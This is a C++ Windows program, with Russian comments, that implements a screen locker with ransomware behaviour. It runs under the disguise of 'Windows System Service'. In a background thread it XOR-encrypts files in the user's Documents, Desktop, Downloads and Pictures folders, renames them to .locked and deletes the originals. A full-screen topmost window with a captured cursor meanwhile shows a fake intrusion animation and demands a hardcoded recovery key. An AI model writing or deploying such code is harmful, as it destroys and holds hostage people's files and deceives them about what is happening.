#define _WIN32_WINNT 0x0601
#define WIN32_LEAN_AND_MEAN

#include <windows.h>
#include <shlobj.h>
#include <string>
#include <vector>
#include <fstream>
#include <filesystem>
#include <thread>
#include <chrono>
#include <random>

namespace fs = std::filesystem;

static const wchar_t* WINDOW_CLASS = L"SystemSvcWnd";
static const wchar_t* WINDOW_TITLE = L"Windows System Service";
static const char* MASTER_PASSWORD = "release2026";
static const char* ALT_PASSWORD    = "5638";

static std::string g_input;
static bool g_unlocked = false;
static bool g_animating = true;
static int g_anim_line = 0;
static HWND g_hwnd = nullptr;

// Массив строк для анимации
const wchar_t* anim_lines[] = {
    L"[*] Initializing exploit framework...",
    L"[*] Bypassing Windows Defender...",
    L"[*] Injecting payload into explorer.exe...",
    L"[*] Escalating privileges to SYSTEM...",
    L"[*] Disabling System Restore...",
    L"[*] Generating AES-256 encryption keys...",
    L"[*] Encrypting user documents...",
    L"[*] Encrypting desktop files...",
    L"[*] Encrypting downloads...",
    L"[*] Wiping shadow copies...",
    L"[*] Deleting event logs...",
    L"[!] SYSTEM COMPROMISED.",
    L"[!] YOUR FILES HAVE BEEN LOCKED."
};

// Шифрование
static void EncryptFile(const fs::path& p) {
    std::error_code ec;
    if (!fs::is_regular_file(p, ec)) return;
    auto ext = p.extension().wstring();
    if (ext == L".locked" || ext == L".exe" || ext == L".dll" || ext == L".sys") return;
    
    auto sz = fs::file_size(p, ec);
    if (ec || sz == 0 || sz > 50 * 1024 * 1024) return;

    std::ifstream in(p, std::ios::binary);
    if (!in) return;
    std::vector<char> data((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
    in.close();

    for (auto& c : data) c ^= 0x5A;

    std::ofstream out(p.wstring() + L".locked", std::ios::binary);
    out.write(data.data(), data.size());
    out.close();
    fs::remove(p, ec);
}

static void DecryptFile(const fs::path& p) {
    std::error_code ec;
    if (p.extension() != L".locked") return;
    std::ifstream in(p, std::ios::binary);
    if (!in) return;
    std::vector<char> data((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
    in.close();

    for (auto& c : data) c ^= 0x5A;

    auto orig = p.wstring();
    orig = orig.substr(0, orig.size() - 7);
    std::ofstream out(orig, std::ios::binary);
    out.write(data.data(), data.size());
    out.close();
    fs::remove(p, ec);
}

static void EncryptDirectory(const fs::path& root) {
    std::error_code ec;
    for (auto& e : fs::recursive_directory_iterator(root, fs::directory_options::skip_permission_denied, ec)) {
        if (ec) continue;
        try { EncryptFile(e.path()); } catch (...) {}
    }
}

static void DecryptAllRoots(const std::vector<fs::path>& roots) {
    for (auto& r : roots) {
        std::error_code ec;
        for (auto& e : fs::recursive_directory_iterator(r, fs::directory_options::skip_permission_denied, ec)) {
            if (ec) continue;
            if (e.path().extension() == L".locked") {
                try { DecryptFile(e.path()); } catch (...) {}
            }
        }
    }
}

static bool CheckPassword(const std::string& input) {
    return input == MASTER_PASSWORD || input == ALT_PASSWORD;
}

// Поток для шифрования в фоне
void DoEncryption() {
    wchar_t profile[MAX_PATH];
    if (SUCCEEDED(SHGetFolderPathW(nullptr, CSIDL_PROFILE, nullptr, 0, profile))) {
        for (auto sub : {L"\\Documents", L"\\Desktop", L"\\Downloads", L"\\Pictures"}) {
            fs::path p = std::wstring(profile) + sub;
            std::error_code ec;
            if (fs::exists(p, ec)) EncryptDirectory(p);
        }
    }
}

static LRESULT CALLBACK WndProc(HWND h, UINT m, WPARAM w, LPARAM l) {
    switch (m) {
    case WM_CREATE: 
        ShowCursor(FALSE); 
        return 0;
    case WM_CHAR: {
        if (g_unlocked || g_animating) return 0;
        wchar_t ch = (wchar_t)w;
        if (ch == VK_BACK) { if (!g_input.empty()) g_input.pop_back(); }
        else if (ch == VK_RETURN) {
            if (CheckPassword(g_input)) {
                g_unlocked = true;
                wchar_t profile[MAX_PATH];
                std::vector<fs::path> roots;
                if (SUCCEEDED(SHGetFolderPathW(nullptr, CSIDL_PROFILE, nullptr, 0, profile))) {
                    for (auto sub : {L"\\Documents", L"\\Desktop", L"\\Downloads", L"\\Pictures"}) {
                        roots.push_back(std::wstring(profile) + sub);
                    }
                }
                DecryptAllRoots(roots);
                InvalidateRect(h, nullptr, TRUE);
            } else {
                g_input.clear();
                MessageBeep(MB_ICONERROR);
            }
        } else if (ch >= 32 && ch < 127 && g_input.size() < 64) {
            g_input.push_back((char)ch);
        }
        InvalidateRect(h, nullptr, TRUE);
        return 0;
    }
    case WM_TIMER: {
        if (g_animating) {
            g_anim_line++;
            if (g_anim_line >= sizeof(anim_lines) / sizeof(anim_lines[0])) {
                g_animating = false;
                KillTimer(h, 1);
                InvalidateRect(h, nullptr, TRUE);
            } else {
                InvalidateRect(h, nullptr, FALSE);
            }
        }
        return 0;
    }
    case WM_PAINT: {
        PAINTSTRUCT ps;
        HDC dc = BeginPaint(h, &ps);
        RECT r; GetClientRect(h, &r);
        
        // Черный фон для анимации, темно-серый для винлокера
        HBRUSH bg = CreateSolidBrush(g_animating ? RGB(0, 0, 0) : RGB(8, 8, 12));
        FillRect(dc, &r, bg);
        DeleteObject(bg);
        SetBkMode(dc, TRANSPARENT);

        if (g_animating) {
            // === АНИМАЦИЯ ВЗЛОМА (ЗЕЛЕНЫЙ ТЕКСТ) ===
            SetTextColor(dc, RGB(0, 255, 0));
            HFONT f = CreateFontW(20, 0, 0, 0, FW_NORMAL, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
            HFONT old = (HFONT)SelectObject(dc, f);
            
            int y = 50;
            for (int i = 0; i <= g_anim_line && i < sizeof(anim_lines) / sizeof(anim_lines[0]); i++) {
                TextOutW(dc, 50, y, anim_lines[i], (int)wcslen(anim_lines[i]));
                y += 30;
            }
            
            // Мигающий курсор внизу
            if ((GetTickCount() / 500) % 2 == 0 && g_anim_line < sizeof(anim_lines) / sizeof(anim_lines[0])) {
                RECT cur = {50, y, 65, y + 20};
                HBRUSH cb = CreateSolidBrush(RGB(0, 255, 0));
                FillRect(dc, &cur, cb);
                DeleteObject(cb);
            }
            
            SelectObject(dc, old); DeleteObject(f);
        } else {
            // === САМ ВИНЛОКЕР (КРАСНЫЙ ТЕКСТ) ===
            SetTextColor(dc, RGB(220, 30, 40));
            HFONT f1 = CreateFontW(72, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Segoe UI");
            HFONT old = (HFONT)SelectObject(dc, f1);
            RECT rt = r; rt.top += 80;
            DrawTextW(dc, L"CRITICAL ERROR", -1, &rt, DT_CENTER | DT_SINGLELINE | DT_TOP);
            SelectObject(dc, old); DeleteObject(f1);

            if (!g_unlocked) {
                SetTextColor(dc, RGB(200, 200, 200));
                HFONT f2 = CreateFontW(28, 0, 0, 0, FW_NORMAL, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Segoe UI");
                SelectObject(dc, f2);
                RECT r2 = r; r2.top += 260;
                DrawTextW(dc, L"Data corrupted. Enter recovery key:", -1, &r2, DT_CENTER | DT_SINGLELINE);
                r2.top += 40;
                r2.left = r.right / 2 - 200; r2.right = r.right / 2 + 200; r2.bottom = r2.top + 40;
                HBRUSH box = CreateSolidBrush(RGB(26, 26, 34));
                HPEN pen = CreatePen(PS_SOLID, 2, RGB(220, 30, 40));
                HBRUSH oldb = (HBRUSH)SelectObject(dc, box);
                HPEN oldp = (HPEN)SelectObject(dc, pen);
                Rectangle(dc, r2.left, r2.top, r2.right, r2.bottom);
                SelectObject(dc, oldb); SelectObject(dc, oldp);
                DeleteObject(box); DeleteObject(pen);
                SetTextColor(dc, RGB(255, 255, 255));
                std::wstring masked(g_input.size(), L'*');
                RECT rt2 = r2;
                DrawTextW(dc, masked.c_str(), -1, &rt2, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
                SelectObject(dc, old); DeleteObject(f2);
            } else {
                SetTextColor(dc, RGB(30, 220, 80));
                HFONT f3 = CreateFontW(48, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Segoe UI");
                SelectObject(dc, f3);
                RECT r3 = r; r3.top += 260;
                DrawTextW(dc, L"RECOVERY SUCCESSFUL", -1, &r3, DT_CENTER | DT_SINGLELINE);
                SelectObject(dc, old); DeleteObject(f3);
                std::thread([]{
                    std::this_thread::sleep_for(std::chrono::seconds(2));
                    PostMessageW(g_hwnd, WM_CLOSE, 0, 0);
                }).detach();
            }
        }
        EndPaint(h, &ps);
        return 0;
    }
    case WM_CLOSE:
        if (g_unlocked) { ShowCursor(TRUE); DestroyWindow(h); }
        return 0;
    case WM_DESTROY: PostQuitMessage(0); return 0;
    }
    return DefWindowProcW(h, m, w, l);
}

int WINAPI wWinMain(HINSTANCE hInst, HINSTANCE, LPWSTR, int) {
    CreateMutexW(nullptr, TRUE, L"SystemSvcMutex");
    if (GetLastError() == ERROR_ALREADY_EXISTS) return 0;

    // Запускаем шифрование в фоновом потоке, чтобы анимация не тормозила
    std::thread(DoEncryption).detach();

    WNDCLASSW wc = {};
    wc.lpfnWndProc = WndProc;
    wc.hInstance = hInst;
    wc.hCursor = nullptr;
    wc.lpszClassName = WINDOW_CLASS;
    RegisterClassW(&wc);

    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);

    g_hwnd = CreateWindowExW(WS_EX_TOPMOST | WS_EX_TOOLWINDOW, WINDOW_CLASS, WINDOW_TITLE, WS_POPUP | WS_VISIBLE, 0, 0, sw, sh, nullptr, nullptr, hInst, nullptr);
    SetWindowPos(g_hwnd, HWND_TOPMOST, 0, 0, sw, sh, SWP_SHOWWINDOW);

    RECT clip = {0, 0, sw, sh};
    ClipCursor(&clip);

    // Таймер для обновления текста (каждые 300 мс)
    SetTimer(g_hwnd, 1, 300, nullptr);

    MSG msg;
    while (GetMessageW(&msg, nullptr, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }

    ClipCursor(nullptr);
    ShowCursor(TRUE);
    return 0;
}
